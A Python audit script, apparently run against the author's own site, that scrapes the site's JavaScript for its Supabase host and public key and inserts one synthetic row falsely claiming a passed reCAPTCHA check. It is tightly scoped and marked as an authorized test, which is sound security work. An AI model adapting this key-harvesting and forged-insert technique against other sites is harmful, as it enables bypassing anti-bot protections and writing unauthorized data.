"""One explicitly marked, non-retried anonymous insert for the owner's site.

Runs on the configured Kali guest. The client key and response body never
leave this process. The marker is synthetic and contains no user data.
"""
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

from .web_probe import read, opener  # Removed when appended to web_probe.py for Kali.


EXPECTED_ORIGIN = 'https://capstone12.duckdns.org'
EXPECTED_SUPABASE_HOST = 'wmefctpemvxkqjsgzfkc.supabase.co'


def main(origin, record_id, marker):
    result = {'origin': origin, 'record_id': record_id, 'marker': marker,
              'status': 'not_attempted', 'http_status': None}
    if origin != EXPECTED_ORIGIN:
        result['reason'] = 'origin_mismatch'
        return result
    try:
        status, data, clipped = read(origin)
        if status != 200 or clipped:
            result['reason'] = 'page_unavailable'
            return result
        html = data.decode('utf-8', 'replace')
        assets = re.findall(r'<script\b[^>]*\bsrc=["\']([^"\']+\.js(?:\?[^"\']*)?)["\']', html, re.I)
        bundle = ''
        for src in assets[:3]:
            js_url = urllib.parse.urljoin(origin + '/', src)
            if urllib.parse.urlsplit(js_url).hostname != urllib.parse.urlsplit(origin).hostname:
                continue
            code, js, too_large = read(js_url, limit=2_000_000)
            if code == 200 and not too_large:
                bundle += js.decode('utf-8', 'replace') + '\n'
        host = re.search(r'https://[a-z0-9-]+\.supabase\.co', bundle)
        key = (re.search(r'sb_publishable_[A-Za-z0-9_-]{15,}', bundle)
               or re.search(r'eyJ[A-Za-z0-9_-]{30,}\.[A-Za-z0-9_-]{30,}\.[A-Za-z0-9_-]{20,}', bundle))
        if not host or not key or urllib.parse.urlsplit(host.group()).hostname != EXPECTED_SUPABASE_HOST:
            result['reason'] = 'project_or_public_key_not_found'
            return result
        # Exactly one synthetic row: deliberately unverified reCAPTCHA claims.
        payload = {'id': record_id, 'page_url': origin, 'action': 'submit',
                   'recaptcha_ok': True, 'recaptcha_score': 1.0,
                   'recaptcha_hostname': 'audit.invalid', 'user_agent': 'CTF-Agent-Audit/1.0',
                   'viewport_w': 1, 'viewport_h': 1,
                   'started_at_ms': 1, 'ended_at_ms': 2, 'event_count': 0,
                   'meta': {'audit_marker': marker, 'purpose': 'authorized_security_test'}}
        request = urllib.request.Request(
            host.group() + '/rest/v1/captcha_sessions',
            data=json.dumps(payload).encode('utf-8'), method='POST',
            headers={'apikey': key.group(), 'Authorization': 'Bearer ' + key.group(),
                     'Content-Type': 'application/json', 'Prefer': 'return=minimal',
                     'User-Agent': 'CTF-Agent-Audit/1.0'})
        result['status'] = 'attempted'  # Network ambiguity must not cause a retry.
        try:
            with opener.open(request, timeout=15) as response:
                result['http_status'] = response.status
                response.read(512)
                result['status'] = 'accepted' if response.status in (200, 201, 204) else 'rejected'
        except urllib.error.HTTPError as exc:
            result['http_status'] = exc.code
            exc.read(512)
            result['status'] = 'rejected'
        except (urllib.error.URLError, TimeoutError, OSError):
            result['status'] = 'uncertain'
            result['reason'] = 'request_or_response_unavailable'
    except (ValueError, urllib.error.URLError, TimeoutError, OSError) as exc:
        result['reason'] = type(exc).__name__
    return result


if __name__ == '__main__':
    print(json.dumps(main(*sys.argv[1:4]), ensure_ascii=False))
